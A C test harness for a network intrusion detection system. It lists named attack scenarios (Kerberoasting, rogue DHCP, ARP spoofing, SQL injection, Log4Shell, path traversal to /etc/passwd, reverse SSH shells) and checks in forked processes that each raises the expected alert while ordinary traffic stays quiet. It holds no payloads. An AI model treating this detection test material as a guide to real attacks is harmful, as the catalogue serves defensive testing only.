    ATTACK(a_kerberoast_aes, "Kerberoasting with AES", "Kerberoasting", PC, MEDIUM),
    ATTACK(a_asrep, "AS-REP roasting", "AS-REP Roasting", PC, HIGH),
    ATTACK(a_responder, "one device answers for every name", "Poisoning", PC2, HIGH),
    ATTACK(a_wpad, "a device claims to be the proxy", "Poisoning", PC2, HIGH),
    ATTACK(a_dhcp_unwatched, "a false DHCP server that nobody watches", "Rogue DHCP", STRANGER, CRITICAL),
    ATTACK(a_dhcp_home, "somebody plugs in a router from home", "Rogue DHCP", "192.168.1.1", HIGH),
    ATTACK(a_arp_unwatched, "a false router, the victim is not watched", "ARP Spoof", GW, CRITICAL),
    ATTACK(a_ssh_reverse, "a shell inside an outgoing SSH connection", "SSH Reverse", PC, MEDIUM),
    ATTACK(a_sqli, "SQL injection in an address", "SQL Injection", NET, HIGH),
    ATTACK(a_sqli_h2, "SQL injection over HTTP/2", "SQL Injection", NET, HIGH),
    ATTACK(a_sqli_chunks, "SQL injection cut into chunks", "SQL Injection", NET, HIGH),
    ATTACK(a_command_gzip, "a command in a request with gzip", "Command Injection", NET, MEDIUM),
    ATTACK(a_smuggling, "a request with two lengths", "HTTP Request Smuggling", NET, MEDIUM),
    ATTACK(a_ssh_443, "SSH over the port of the web", "SSH On A Web Port", PC, MEDIUM),
    ATTACK(o_inventory, "somebody asks for every address, for half an hour", "ARP Network Discovery", DC, MEDIUM),
    ATTACK(a_ssh_2222, "SSH guessing on port 2222", "SSH Brute Force", PC2, HIGH),
    ATTACK(a_sqli_body, "SQL injection in a form", "SQL Injection", NET, HIGH),
    ATTACK(a_log4shell, "Log4Shell in disguise", "Log4Shell", NET, CRITICAL),
    ATTACK(a_log4shell_plain, "Log4Shell", "Log4Shell", NET, CRITICAL),
    ATTACK(a_traversal, "path traversal to /etc/passwd", "File Access", NET, HIGH),
    ATTACK(a_cmd, "a command in an address", "Command Injection", NET, HIGH),
    ATTACK(a_gap, "an attack cut in two after a lost packet", "SQL Injection", NET, HIGH),
    ATTACK(a_beacon_google, "a callback that calls itself Google", "Beacon", PC, LOW),
    ATTACK(a_beacon_public_lan, "a callback from a LAN with public addresses", "Beacon", "193.140.50.5", LOW),
    ATTACK(a_server_edge, "a server with 90 partners opens remote desktop to a new one", "New Lateral Edge", DC, MEDIUM),
};

static void start(void) {
    GWM = lab_office[H_GW].mac;
    SENSM = lab_office[H_SENSOR].mac;
    srand(7);
    ids_init();
    ids_set_network_range("192.168.50.0/24");
    ids_set_mac_context(SENSM, GWM, GW, SENSOR);
    static char more[100][20];
    const char *w[H_COUNT + 100];
    int n = 0;
    for (int i = 0; i < H_COUNT; i++) w[n++] = lab_office[i].ip;
    for (int i = 0; i < 100; i++) { snprintf(more[i], 20, "192.168.50.%d", 100 + i); w[n++] = more[i]; }
    ids_scope_set(w, n);
    T = 1767600000.0;
}

/* 0 = as it should be. What is wrong goes to stdout, the parent prints it. */
static int judge(const Scene *s, int verbose) {
    static IdsGuiAlert a[IDS_MAX_GUI_ALERTS];
    start();
    s->run();
    for (int i = 0; i < 8; i++) { T += 1; arp(lab_office[H_PRINTER].mac, 1, lab_office[H_PRINTER].mac, lab_office[H_PRINTER].ip, "00:00:00:00:00:00", GW); }      /* life goes on */
    lanes_close(g_lanes);
    int n = ids_get_alerts_snapshot(a, IDS_MAX_GUI_ALERTS), bad = s->sig != NULL;
    for (int i = 0, shown = 0; i < n; i++) {
        int sev = ash_sev_parse(a[i].severity), wrong = 0;
        if (!s->sig) wrong = sev > ASH_SEV_LOW;
        else if (strstr(a[i].sig_name, s->sig) && sev >= (int)s->at_least && (!strcmp(a[i].src_ip, s->who) || !strcmp(a[i].dst_ip, s->who))) bad = 0;
        if (!s->sig && wrong) bad = 1;
        if ((wrong || s->sig || verbose) && (verbose || shown++ < 4))
            printf("          %-8s %3d  %s | %s -> %s | %.110s\n", a[i].severity, a[i].confidence, a[i].sig_name, a[i].src_ip, a[i].dst_ip, a[i].description);
    }
    /* One matter, one alert: whoever repeats himself hides the rest. */
    for (int i = 0; i < n; i++) {
        int same = 0;
        for (int k = 0; k < n; k++) same += !strcmp(a[i].sig_name, a[k].sig_name) && !strcmp(a[i].src_ip, a[k].src_ip) && !strcmp(a[i].severity, a[k].severity);
        if (same <= 4) continue;
        printf("          %d times: %s | %s\n", same, a[i].sig_name, a[i].src_ip);
        bad = 1;
        break;
    }
    fflush(stdout);
    return bad;
}

int main(int argc, char **argv) {
    const int count = (int)(sizeof(k_scenes) / sizeof(*k_scenes));
    lab_isolate("lab_quality");
    int fp = 0, fn = 0, quiet = 0, seen = 0;
    enum { AT_ONCE = 6 };
    struct { pid_t pid; int fd; } run[AT_ONCE];
    for (int from = 0; from < count; from += AT_ONCE) {
        int k = 0;
        for (; k < AT_ONCE && from + k < count; k++) {
            int p[2];
            run[k].pid = 0;
            if (argc > 1 && !strstr(k_scenes[from + k].name, argv[1])) continue;
            fflush(stdout);
            if (pipe(p) != 0 || (run[k].pid = fork()) < 0) return 1;
            if (!run[k].pid) { dup2(p[1], 1); close(p[0]); close(p[1]); _exit(judge(&k_scenes[from + k], argc > 1)); }
            close(p[1]);
            run[k].fd = p[0];
        }
        for (int i = 0; i < k; i++) {
            const Scene *s = &k_scenes[from + i];
            if (!run[i].pid) continue;
            static char out[65536];
            size_t len = 0;
            ssize_t r;
            while ((r = read(run[i].fd, out + len, sizeof(out) - 1 - len)) > 0) len += (size_t)r;
            out[len] = 0;
            close(run[i].fd);
            int st = 0;
            waitpid(run[i].pid, &st, 0);
            int ok = WIFEXITED(st) && WEXITSTATUS(st) == 0;
            if (s->sig) { seen += ok; fn += !ok; } else { quiet += ok; fp += !ok; }
            LAB_CHECK(ok, "%s %s", s->sig ? "attack:  " : "ordinary:", s->name);
            if (!ok || argc > 1) fputs(len ? out : "          no alert\n", stdout);
        }
    }
    lab_note("ordinary traffic: %d of %d scenarios quiet, attacks: %d of %d seen", quiet, quiet + fp, seen, seen + fn);
    return lab_finish();
}
